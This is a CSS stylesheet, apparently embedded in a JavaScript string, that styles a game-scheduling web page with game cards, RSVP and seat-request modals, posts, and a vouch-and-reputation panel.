.hgs-body{max-width:1100px;margin:30px auto 0;padding:0 20px;display:grid;grid-template-columns:1fr 320px;gap:24px}
@media (max-width: 900px){.hgs-body{grid-template-columns:minmax(0,1fr)}}
.hgs-section{background:rgba(15,23,42,.55);border:1px solid rgba(148,163,184,.12);border-radius:14px;padding:20px;margin-bottom:18px}
.hgs-section h2{font-size:14px;letter-spacing:1.5px;color:rgba(255,255,255,.55);margin:0 0 14px;font-weight:800}
.hgs-section p{color:rgba(255,255,255,.5);font-size:13px;font-style:italic;line-height:1.55;margin:0;white-space:pre-wrap}
.hgs-empty{color:rgba(255,255,255,.4);text-align:center;padding:20px;font-size:14px}
.hgs-games-list{display:flex;flex-direction:column;gap:10px}
.hgs-game-card{display:flex;align-items:stretch;gap:14px;padding:14px;background:rgba(0,0,0,.25);border:1px solid rgba(148,163,184,.1);border-radius:10px}
.hgs-game-date{flex-shrink:0;width:72px;padding:8px;background:linear-gradient(135deg,#0ea5e9,#0369a1);border-radius:8px;color:#fff;display:flex;flex-direction:column;align-items:center;justify-content:center;text-align:center}
.hgs-game-mon{font-size:12px;letter-spacing:1px;font-weight:700;opacity:.85}
.hgs-game-day{font-size:24px;font-weight:900;line-height:1}
.hgs-game-dow{font-size:12px;letter-spacing:.5px;opacity:.85;margin-top:2px}
.hgs-game-body{flex:1;min-width:0}
.hgs-game-body h3{font-size:16px;font-weight:700;margin:0 0 4px}
.hgs-game-meta{font-size:13px;color:rgba(255,255,255,.55);display:flex;gap:6px;flex-wrap:wrap}
.hgs-game-desc{font-size:13px;color:rgba(255,255,255,.5);margin:6px 0 0 !important}
.hgs-game-rsvp{padding:8px 14px;background:rgba(14,165,233,.18);color:#7dd3fc;border:1px solid rgba(14,165,233,.45);border-radius:8px;font-weight:700;font-size:13px;cursor:pointer;align-self:center;flex-shrink:0;transition:background .15s ease,transform .1s ease}
@media (max-width: 480px){.hgs-game-card{flex-wrap:wrap}.hgs-game-body{flex:1 1 120px}.hgs-game-rsvp{flex:1 0 100%;min-height:44px}}
.hgs-game-rsvp:hover{background:rgba(14,165,233,.28);color:#fff}
.hgs-game-rsvp:active{transform:scale(.97)}
.hgs-seat-backdrop{position:fixed;inset:0;background:rgba(5,8,15,.78);backdrop-filter:blur(6px);z-index:12000;display:flex;align-items:center;justify-content:center;padding:20px;padding-top:max(env(safe-area-inset-top,0px),20px);padding-bottom:max(env(safe-area-inset-bottom,0px),20px);box-sizing:border-box;animation:hgs-seat-fade .15s ease-out}
@keyframes hgs-seat-fade{from{opacity:0}to{opacity:1}}
.hgs-seat-modal{background:linear-gradient(180deg,#152036 0%,#0d1626 100%);border:1px solid rgba(148,163,184,.16);border-radius:16px;padding:24px;max-width:480px;width:100%;color:#fff;box-shadow:0 20px 60px rgba(0,0,0,.5);animation:hgs-seat-rise .18s ease-out}
.hgs-seat-modal-wide{max-width:720px;max-height:100%;overflow-y:auto;overscroll-behavior:contain;padding:clamp(14px,4vw,20px)}
.hgs-seat-header{display:flex;align-items:flex-start;justify-content:space-between;gap:12px;margin-bottom:16px}
.hgs-seat-close{background:transparent;border:none;color:#94a3b8;font-size:28px;line-height:1;cursor:pointer;padding:0 4px;margin:-4px -4px 0 0;min-width:44px;min-height:44px;display:inline-flex;align-items:center;justify-content:center;touch-action:manipulation;-webkit-tap-highlight-color:transparent}
.hgs-seat-close:hover{color:#fff}
@keyframes hgs-seat-rise{from{opacity:0;transform:translateY(8px)}to{opacity:1;transform:translateY(0)}}
.hgs-seat-title{font-size:20px;font-weight:700;margin:0 0 6px !important;color:#fff;line-height:1.3}
.hgs-seat-sub{font-size:13px;color:rgba(255,255,255,.6);margin:0 0 14px !important}
.hgs-seat-body{font-size:14px;color:rgba(255,255,255,.8);margin:0 0 16px !important;line-height:1.5}
.hgs-seat-hint{font-size:13px;color:rgba(255,255,255,.55);margin:0 0 16px !important;line-height:1.5;padding:10px 12px;background:rgba(79,156,255,.08);border-left:3px solid rgba(79,156,255,.5);border-radius:4px}
.hgs-seat-label{display:block;margin-bottom:14px;font-size:13px;color:rgba(255,255,255,.7);font-weight:600}
.hgs-seat-label > span{display:block;margin-bottom:6px}
.hgs-seat-label small{display:block;text-align:right;margin-top:4px;font-size:12px;color:rgba(255,255,255,.4)}
.hgs-seat-textarea{width:100%;box-sizing:border-box;padding:10px 12px;background:rgba(0,0,0,.3);border:1px solid rgba(148,163,184,.18);border-radius:8px;color:#fff;font-family:inherit;font-size:14px;line-height:1.5;resize:vertical;min-height:72px}
.hgs-seat-request{display:flex;flex-direction:column;gap:12px;padding:4px 0 2px}
.hgs-seat-request-lead{margin:0;font-size:15px;font-weight:700;color:#fff;line-height:1.4}
.hgs-seat-request-note{margin:0;font-size:13px;color:rgba(255,255,255,.6);line-height:1.5}
.hgs-seat-request-label{font-size:12px;font-weight:600;color:rgba(255,255,255,.7)}
.hgs-seat-request-input{width:100%;box-sizing:border-box;padding:10px 12px;background:rgba(0,0,0,.3);border:1px solid rgba(148,163,184,.18);border-radius:8px;color:#fff;font-family:inherit;font-size:14px;line-height:1.5;resize:vertical}
.hgs-seat-request select.hgs-seat-request-input{min-height:44px;color-scheme:dark}
.hgs-seat-request input.hgs-seat-request-input{min-height:44px}
.hgs-seat-textarea:focus{outline:none;border-color:rgba(79,156,255,.6);background:rgba(0,0,0,.4)}
.hgs-seat-error{background:rgba(239,68,68,.12);color:#fca5a5;border:1px solid rgba(239,68,68,.3);border-radius:8px;padding:10px 12px;font-size:13px;margin-bottom:12px}
.hgs-seat-summary{margin:0 0 20px;padding:12px 14px;background:rgba(0,0,0,.25);border-radius:8px}
.hgs-seat-summary div{display:flex;justify-content:space-between;padding:6px 0;font-size:13px}
.hgs-seat-summary dt{color:rgba(255,255,255,.5);font-weight:600}
.hgs-seat-summary dd{margin:0;color:#fff;font-weight:600;text-align:right}
.hgs-seat-actions{display:flex;gap:10px;justify-content:flex-end}
.hgs-seat-btn{padding:10px 18px;border-radius:8px;font-weight:700;font-size:14px;cursor:pointer;border:1px solid transparent;transition:background .15s ease,transform .1s ease}
.hgs-seat-btn:active{transform:scale(.97)}
.hgs-seat-btn:disabled{opacity:.5;cursor:not-allowed}
.hgs-seat-btn-ghost{background:transparent;color:rgba(255,255,255,.65);border-color:rgba(148,163,184,.2)}
.hgs-seat-btn-ghost:hover:not(:disabled){background:rgba(255,255,255,.06);color:#fff}
.hgs-seat-btn-primary{background:linear-gradient(180deg,#0ea5e9 0%,#0284c7 100%);color:#fff;box-shadow:0 4px 14px rgba(14,165,233,.4)}
.hgs-seat-btn-primary:hover:not(:disabled){background:linear-gradient(180deg,#38bdf8 0%,#0ea5e9 100%)}
.hgs-posts{display:flex;flex-direction:column;gap:12px}
.hgs-post{background:rgba(0,0,0,.2);border:1px solid rgba(148,163,184,.08);border-radius:10px;padding:14px}
.hgs-post header{display:flex;gap:8px;align-items:center;margin-bottom:8px;font-size:13px;color:rgba(255,255,255,.6)}
.hgs-post header strong{color:#fff;font-size:14px;font-weight:700}
.hgs-post-pin{background:rgba(14,165,233,.15);color:#38bdf8;padding:2px 8px;border-radius:10px;font-size:12px;font-weight:700;margin-left:auto}
.hgs-post p{margin:0 !important;color:rgba(255,255,255,.8) !important}
.hgs-post footer{margin-top:8px;font-size:12px;color:rgba(255,255,255,.4);display:flex;gap:6px}
.hgs-kv{margin:0;padding:0}
.hgs-kv div{display:flex;justify-content:space-between;padding:8px 0;border-bottom:1px dashed rgba(148,163,184,.08);font-size:13px}
.hgs-kv div:last-child{border-bottom:none}
.hgs-kv dt{color:rgba(255,255,255,.5);font-weight:600}
.hgs-kv dd{margin:0;color:#fff;font-weight:600;text-align:right}
.hgs-card{padding:18px}
.hgs-share-url{font-size:12px;color:rgba(255,255,255,.5);word-break:break-all;background:rgba(0,0,0,.3);padding:8px 10px;border-radius:6px;margin-bottom:8px;font-family:monospace}
.hgs-footer-link{text-align:center;padding:20px 0;font-size:13px}
.hgs-back-btn{ display:inline-flex; box-sizing:border-box; width:min(100%,180px); min-width:44px; min-height:44px; align-items:center; justify-content:center; color:rgba(14,165,233,.8); font-size:13px; font-weight:600; cursor:pointer; padding:0 18px; text-decoration:none; border: 3px solid transparent; border-image: var(--sd-body-image, url('/images/smarterdesign/chrome-row.webp') 13 / 4px stretch); outline: var(--sd-body-outline); outline-offset: var(--sd-body-offset); background: linear-gradient(180deg, #263f58, #112338 39%, #071420 77%, #12283c) padding-box; border-radius: var(--sd-body-radius, 0); box-shadow: none; color: #f2f7ff; }
.hgs-back-btn:hover{color:#38bdf8}
/* ── Vouch & Reputation ── */
.hgs-vouch-count-btn{display:inline-flex;align-items:center;justify-content:center;gap:5px;box-sizing:border-box;min-width:44px;min-height:44px;background:rgba(34,211,238,.08);border:1px solid rgba(34,211,238,.2);border-radius:20px;color:#22d3ee;font-size:12px;font-weight:600;cursor:pointer;padding:3px 10px;transition:all .15s;white-space:nowrap}
.hgs-vouch-count-btn:hover{background:rgba(34,211,238,.18);border-color:rgba(34,211,238,.5)}
.hgs-vouch-count-btn strong{color:#fff;font-weight:700}
.hgs-rep-badge{display:inline-flex;align-items:center;gap:5px;border-radius:20px;padding:4px 10px;font-size:12px;font-weight:700;margin-top:8px;letter-spacing:.3px}
.hgs-vouch-btn{padding:10px 16px;background:rgba(34,211,238,.1);color:#22d3ee;border:1.5px solid rgba(34,211,238,.35);border-radius:8px;font-size:13px;font-weight:800;letter-spacing:.3px;cursor:pointer;transition:all .15s;display:inline-flex;align-items:center;gap:6px}
.hgs-vouch-btn:hover:not(:disabled){background:rgba(34,211,238,.2);border-color:rgba(34,211,238,.6)}
.hgs-vouch-btn:disabled{opacity:.5;cursor:not-allowed}
.hgs-vouch-btn-on{background:rgba(34,211,238,.22);color:#fff;border-color:#22d3ee;box-shadow:0 0 12px rgba(34,211,238,.2)}
/* ── Vouchers Modal ── */
.hgs-vouchers-modal{background:linear-gradient(180deg,#152036 0%,#0d1626 100%);border:1px solid rgba(148,163,184,.16);border-radius:16px;padding:24px;max-width:440px;width:100%;color:#fff;box-shadow:0 20px 60px rgba(0,0,0,.5);animation:hgs-seat-rise .18s ease-out;max-height:min(85dvh,100%);overflow-y:auto;overscroll-behavior:contain}
.hgs-vouchers-list{display:flex;flex-direction:column;gap:10px;max-height:340px;overflow-y:auto}
.hgs-voucher-row{display:flex;align-items:center;gap:12px;padding:10px 12px;background:rgba(255,255,255,.04);border-radius:10px;border:1px solid rgba(148,163,184,.08)}
.hgs-voucher-avatar{width:40px;height:40px;border-radius:50%;background:#1e293b;border:2px solid rgba(34,211,238,.3);overflow:hidden;flex-shrink:0;display:flex;align-items:center;justify-content:center;font-size:16px;font-weight:700;color:#22d3ee}
.hgs-voucher-avatar img{width:100%;height:100%;object-fit:cover}
.hgs-voucher-info{flex:1;min-width:0}
.hgs-voucher-info strong{display:block;font-size:14px;font-weight:700;color:#fff;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.hgs-voucher-info span{display:block;font-size:12px;color:rgba(255,255,255,.4);margin-top:2px}
.hgs-voucher-check{flex-shrink:0;width:28px;height:28px;background:rgba(34,211,238,.1);border-radius:50%;display:flex;align-items:center;justify-content:center}
`;
